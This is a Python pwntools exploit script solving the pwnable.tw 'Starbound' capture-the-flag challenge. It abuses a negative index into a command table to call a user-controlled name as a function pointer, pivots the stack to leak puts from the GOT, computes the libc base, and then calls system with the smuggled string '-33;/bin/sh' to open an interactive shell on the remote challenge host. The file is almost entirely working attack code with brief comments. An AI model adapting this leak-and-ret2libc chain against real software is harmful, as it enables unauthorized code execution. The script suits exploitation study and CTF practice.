#!/usr/bin/env python3
# Starbound (pwnable.tw) - index -33 into cmds[] calls name[0:4] as a function ptr.
# Stage 1: name = "add esp,0x1c; ret" pivot -> puts(puts@GOT) leak, return to main.
# Stage 2: name = system -> dispatch input doubles as system() argument:
#          strtol("-33;/bin/sh") = -33, system("-33;/bin/sh") spawns a shell.
import os
from sys import argv
from pwn import *

context.arch = 'i386'
binary = ELF('starbound', checksec=False)
PUTS_PLT = binary.plt['puts']
PUTS_GOT = binary.got['puts']
MAIN = binary.symbols['main']
PIVOT = 0x08048e48  # add esp,0x1c; ret (show_main_menu epilogue)
PROMPT = b'> '

if len(argv) >= 2 and argv[1] == '-r':
    p = remote('chall.pwnable.tw', 10202)
    PUTS_OFF = 0x5fca0     # remote glibc 2.23 (Ubuntu 2.23-0ubuntu10, i386)
    SYSTEM_OFF = 0x3ada0
else:
    libc = ELF('/usr/lib32/libc.so.6', checksec=False)
    PUTS_OFF = libc.symbols['puts']
    SYSTEM_OFF = libc.symbols['system']
    here = os.path.dirname(os.path.abspath('starbound'))
    p = binary.process(env={'LD_LIBRARY_PATH': here})

s = lambda x, r="": p.sendafter(r, x) if r else p.send(x)
sl = lambda x, r="": p.sendlineafter(r, x) if r else p.sendline(x)


def set_name(addr):
    # assumes we are at a menu prompt; ends back at the settings prompt
    p.sendline(b'6')                       # main menu -> Settings
    p.recvuntil(PROMPT)
    p.sendline(b'2')                       # settings -> Name
    p.recvuntil(b'Enter your name: ')
    # trailing bytes: cmd_set_name zeroes the last byte read
    p.send(p32(addr) + b'A' * 8)
    p.recvuntil(PROMPT)


p.recvuntil(PROMPT)
set_name(PIVOT)

# Pivot math: at the dispatch call, buf = esp+0x14 (retaddr at esp).
# "add esp,0x1c; ret" pops the dword at buf+8 as eip, esp = buf+12.
rop = p32(PUTS_PLT) + p32(MAIN) + p32(PUTS_GOT)
stage1 = b'-33' + b'A' * 5 + rop
p.send(stage1)

leak = p.recv(4)
puts_addr = u32(leak)
libc_base = puts_addr - PUTS_OFF
system_addr = libc_base + SYSTEM_OFF
log.info('puts leak = %#x, libc base = %#x, system = %#x',
         puts_addr, libc_base, system_addr)

# Returning to main re-runs init(), which resets the name: set it again.
p.recvuntil(PROMPT)
set_name(system_addr)
p.send(b'-33;/bin/sh\x00')

p.interactive()
